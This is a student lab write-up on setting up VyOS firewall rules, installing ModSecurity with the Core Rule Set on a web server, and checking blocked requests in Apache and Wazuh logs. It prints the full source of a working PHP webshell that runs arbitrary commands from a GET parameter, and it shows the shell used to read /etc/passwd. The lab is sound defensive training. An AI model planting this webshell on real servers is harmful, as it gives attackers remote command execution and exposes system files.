In this lab, I will alter web01 by adding a Web Application Firewall (WAF). The Wazuh agent should already be sending Apache error logs. I will then run malicious http requests against web01 to see how the WAF performs. 

Currently, web01's ability to talk to the WAN and the WANs ability to talk to web01 is restricted. VYOS itself cannot filter by domain name such as allowing traffic to updates.centos.org. It has to be by IP address or subnet. For this reason, many organizations go to an internal mirror for this purpose. Instead, I will use a work around.

# WAN-to-DMZ

On FW01: 
```
set firewall name WAN-to-DMZ rule 1 action accept
set firewall name WAN-to-DMZ rule 1 state established enable
```

These commands add a new permanent rule to vyos such that **_established_** connections from the DMZ-to-WAN are allowed back through the WAN-to-DMZ firewall.

# DMZ-to-WAN

On FW01:
```
set firewall name DMZ-to-WAN rule 999 action accept
set firewall name DMZ-to-WAN rule 999 source address 172.16.50.3
```
For the workaround, I will add this temporary rule that will either deleted, disabled or discarded when the software downloading is complete. 

# Adding mod_security, the Core Rule Set, and Php to web01

This command was given to the class by the instructor since many of the mod_security guides online are inaccurate. Once the installation has worked, make sure to delete, disable or discard rule 999. 

```
sudo yum install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y
sudo systemctl restart httpd
```

## Deliverable 1
Show that security2_module is loaded: 

![image](https://github.com/user-attachments/assets/8122de3c-3e12-453a-b346-53978eed65b0)

Show that Apache (httpd) error log is present: 

![image](https://github.com/user-attachments/assets/3baedecb-c998-43bb-b54c-f1cbf25ae511)


## Deliverable 2
Show that rw01 can reach web01

![image](https://github.com/user-attachments/assets/144968d2-ecba-484b-8e29-a075ae5f2947)


# Testing ModSecurity 
Download a php webshell to /var/www/html/shell.php on web01.  I used this [one](https://gist.github.com/joswr1ght/22f40787de19d80d110b37fb79ac3985). 

```
cd /var/www/html
nano shell.php
```

Contents of shell.php
```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

# Deliverable 3
Use the php webshell to execute a command like ifconfig, hostname or whoami.  Provide a screenshot showing remote code execution. 

![image](https://github.com/user-attachments/assets/f317989a-803c-4539-9a38-9a5ec050d4ef)

# Deliverable 4: 
Screenshot of when attempting to run `cat /etc/passwd`

![image](https://github.com/user-attachments/assets/2b3e9510-3ff8-4fa5-bac6-732e73923da1)

# Deliverable 5: 
Find the error or warning associated with Deliverable 4 in the apache error_log.

![image](https://github.com/user-attachments/assets/467d253a-94cc-457e-aee7-4f6d4539c23c)

# Deliverable 6: 
Same events but in Wazuh

![image](https://github.com/user-attachments/assets/cc61e6fb-06c9-4769-8d96-b72f9d9c86d7)

